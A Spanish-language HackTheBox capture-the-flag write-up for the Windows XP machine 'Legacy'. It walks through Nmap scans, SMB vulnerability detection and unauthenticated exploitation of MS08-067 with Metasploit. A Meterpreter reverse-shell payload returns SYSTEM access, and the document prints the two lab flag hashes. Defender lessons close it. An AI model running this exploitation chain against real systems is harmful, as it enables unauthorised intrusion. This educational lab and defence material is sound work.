# Legacy — HackTheBox

<img src="../../../img/writeups/hackthebox-facil-legacy.svg" width="100%" alt="Legacy">

**Dificultad:** Fácil | **SO:** Windows (Windows XP, según `smb-os-discovery`: computer name `LEGACY`, workgroup `HTB`) | **Fecha:** 27/12/2026 | **Autor:** krinoxx | **Plataforma:** [Legacy (HackTheBox)](https://app.hackthebox.com/machines/Legacy)

Máquina fácil y clásica de HackTheBox que no expone ningún servicio web: toda la superficie de ataque visible está en los puertos de red de Windows (RPC, NetBIOS, SMB) sobre un Windows XP sin parchear. El vector de entrada es **MS08-067**, una vulnerabilidad crítica de ejecución remota de código en el servicio Server de Windows por un desbordamiento de pila al canonicalizar rutas en una petición RPC manipulada (**CVE-2008-4250**), explotable de forma no autenticada con el módulo de Metasploit `exploit/windows/smb/ms08_067_netapi`. Al ser una vulnerabilidad del propio servicio del sistema, la explotación entrega directamente una sesión de Meterpreter con privilegios de `NT AUTHORITY\SYSTEM`, sin necesidad de ninguna fase adicional de escalada de privilegios.

## Índice
- [Reconocimiento](#reconocimiento)
- [Enumeración de servicios](#enumeración-de-servicios)
- [Acceso inicial](#acceso-inicial)
- [Escalada de privilegios](#escalada-de-privilegios)
- [Lecciones aprendidas](#lecciones-aprendidas)
  - [Desde el punto de vista del atacante](#desde-el-punto-de-vista-del-atacante)
  - [Desde el punto de vista del defensor](#desde-el-punto-de-vista-del-defensor)

---

## Reconocimiento

Se lanza un escaneo rápido de todos los puertos TCP con Nmap, con descubrimiento de host desactivado (`-Pn`), sin resolución de DNS y a ritmo alto (`--min-rate 5000`), guardando la salida en formato "grepable" (`-oG allPorts`).

#### Captura 01 — nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn contra todos los puertos TCP

<img src="capturas/01-nmap-allports.png" width="100%">

```
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.129.227.181 -oG allPorts
```

Aparecen abiertos los puertos 135 (msrpc), 139 (netbios-ssn) y 445 (microsoft-ds), el trío clásico de servicios Windows SMB/RPC, sin ningún puerto adicional. Con un pequeño script de apoyo (`extractPorts`) se extraen esos puertos del fichero `allPorts` y se copian al portapapeles, y con otro script (`whichSystem.py`) se estima el sistema operativo a partir del TTL de la respuesta.

#### Captura 02 — extractPorts sobre allPorts y whichSystem.py estimando el SO por el TTL

<img src="capturas/02-extractports-whichsystem.png" width="100%">

```
extractPorts allPorts
whichSystem.py 10.129.227.181
```

El TTL recibido (127) apunta a un sistema Windows. Con la lista de puertos ya localizada se lanza un escaneo de versiones y scripts por defecto (`-sCV`) dirigido solo a esos puertos.

#### Captura 03 — nmap -sCV dirigido a los puertos 135, 139 y 445

<img src="capturas/03-nmap-scv.png" width="100%">

```
nmap -sCV -p135,139,445 10.129.227.181 -oN targeted
```

El resultado confirma **Windows XP** (CPE `cpe:/o:microsoft:windows_xp::-`, workgroup `HTB`, computer name `legacy` / NetBIOS `LEGACY`) y añade un detalle clave: la firma de mensajes SMB está deshabilitada (`smb-security-mode: message_signing: disabled (dangerous, but default)`), con autenticación a nivel de usuario y uso de la cuenta `guest`. Son indicios de una configuración SMB poco endurecida, típica de versiones antiguas de Windows sin soporte.

## Enumeración de servicios

No hay servicio web ni otros puertos que enumerar en esta máquina, así que el siguiente paso lógico es comprobar si este Windows XP es vulnerable a fallos conocidos de SMB, usando la categoría de scripts `smb-vuln*` de Nmap contra el puerto 445.

#### Captura 04 — nmap --script "smb-vuln*" -p445 detectando MS17-010 y MS08-067

<img src="capturas/04-nmap-smb-vuln.png" width="100%">

```
nmap --script "smb-vuln*" -p445 10.129.227.181
```

El escaneo marca el host como **VULNERABLE** tanto a **MS17-010** (`CVE-2017-0143`, EternalBlue) como a **MS08-067** (`CVE-2008-4250`), esta última disponible desde 2008 en Microsoft Server Service y con exploit público maduro.

#### Captura 05 — Continuación de la salida anterior, con el detalle de MS08-067 y el arranque de msfconsole

<img src="capturas/05-nmap-smb-vuln-cont.png" width="100%">

```
msfconsole -q
use smb-vuln-ms08-067
```

Se intenta cargar un módulo auxiliar `smb-vuln-ms08-067` en Metasploit pero no existe con ese nombre exacto (`Failed to load module`), así que se busca el término correcto dentro de la consola.

#### Captura 06 — search ms08-067 listando el módulo exploit/windows/smb/ms08_067_netapi

<img src="capturas/06-msf-search.png" width="100%">

```
search ms08-067
```

La búsqueda localiza el módulo de explotación `exploit/windows/smb/ms08_067_netapi`, con rango "great" y check disponible, listo para usarse contra el objetivo.

## Acceso inicial

Se selecciona el exploit y se configuran los parámetros mínimos: el objetivo remoto (`RHOSTS`) y la IP local para el handler de la reverse shell (`LHOST`), dejando el payload por defecto (`windows/meterpreter/reverse_tcp`).

#### Captura 07 — use, set RHOSTS/LHOST y run contra exploit/windows/smb/ms08_067_netapi

<img src="capturas/07-msf-exploit.png" width="100%">

```
use exploit/windows/smb/ms08_067_netapi
set RHOSTS 10.129.227.181
set LHOST 10.10.15.114
run
```

El módulo detecta automáticamente el objetivo y lanza el exploit, obteniendo una sesión de Meterpreter. Al comprobar el usuario y abrir una shell interactiva se confirma el nivel de privilegio obtenido.

#### Captura 08 — getuid y shell mostrando NT AUTHORITY\SYSTEM en Windows XP

<img src="capturas/08-meterpreter-getuid.png" width="100%">

```
getuid
shell
```

La sesión responde directamente como `NT AUTHORITY\SYSTEM` sobre un `Microsoft Windows XP [Version 5.1.2600]`, es decir, la máquina queda comprometida con el máximo privilegio en el mismo paso de explotación, sin necesidad de ninguna técnica adicional de post-explotación para escalar.

Con la shell ya en `C:\WINDOWS\system32>`, se navega por el sistema de archivos para localizar las flags.

#### Captura 09 — dir en C:\ mostrando las carpetas Documents and Settings, Program Files y WINDOWS

<img src="capturas/09-dir-c.png" width="100%">

```
dir
```

Se localiza la carpeta `Documents and Settings`, donde residen los perfiles de usuario de Windows XP, incluido el de `Administrator` (la flag de root) y el de `john` (la flag de usuario).

#### Captura 10 — type root.txt en el escritorio de Administrator

<img src="capturas/10-root-txt.png" width="100%">

```
type root.txt
```

```
993442d258b0e0ec917cae9e695d5713
```

#### Captura 11 — type user.txt en el escritorio de john

<img src="capturas/11-user-txt.png" width="100%">

```
type user.txt
```

```
e69af0e4f443de7e36876fda4ec7644f
```

## Escalada de privilegios

No ha sido necesaria ninguna escalada de privilegios: el exploit MS08-067 compromete directamente el servicio Server de Windows, que se ejecuta con privilegios de `SYSTEM`, por lo que la sesión de Meterpreter se obtiene ya con el máximo nivel de privilegio del sistema desde el primer momento.

## Lecciones aprendidas

### Desde el punto de vista del atacante

- Ante un objetivo Windows sin servicios web, conviene mirar primero si el conjunto de puertos SMB/RPC corresponde a un sistema operativo antiguo (Windows XP, 2003) y comprobar de inmediato las vulnerabilidades SMB clásicas con los scripts `smb-vuln*` de Nmap antes de buscar otros vectores.
- Que Nmap marque varias vulnerabilidades a la vez (aquí MS17-010 y MS08-067) no significa que haya que usar la más reciente o conocida: conviene revisar cuál tiene un exploit estable y fiable disponible, como ocurre con `ms08_067_netapi` en Metasploit.
- Al buscar un módulo en Metasploit por el nombre exacto de un script de Nmap (`smb-vuln-ms08-067`) puede no coincidir con el nombre real del módulo; conviene usar `search` con el identificador de la vulnerabilidad (`ms08-067`) en vez de adivinar la ruta completa.
- Al ser una vulnerabilidad del servicio Server de Windows (que corre como `SYSTEM`), MS08-067 entrega la sesión con el máximo privilegio directamente: no hace falta buscar ninguna vía adicional de escalada de privilegios en esta máquina.

### Desde el punto de vista del defensor

- Aplicar el parche de MS08-067 (octubre de 2008) o, si el sistema ya no recibe soporte, deshabilitar o aislar el servicio Server/RPC expuesto, elimina este vector de ataque de raíz.
- Habilitar la firma de mensajes SMB como obligatoria, ya que Nmap detecta aquí que está deshabilitada por defecto.
- Restringir el acceso a los puertos 135, 139 y 445 desde redes no confiables mediante firewall, ya que estos servicios no deberían estar expuestos directamente a Internet.
- Mantener sistemas operativos fuera de soporte (como Windows XP) fuera de redes de producción, o aislados y con mitigaciones compensatorias, dado que ya no reciben parches de seguridad de forma rutinaria y acumulan múltiples vulnerabilidades críticas conocidas (como demuestra que esta misma máquina sea vulnerable también a MS17-010).

---

*Writeup educativo en entorno controlado.*
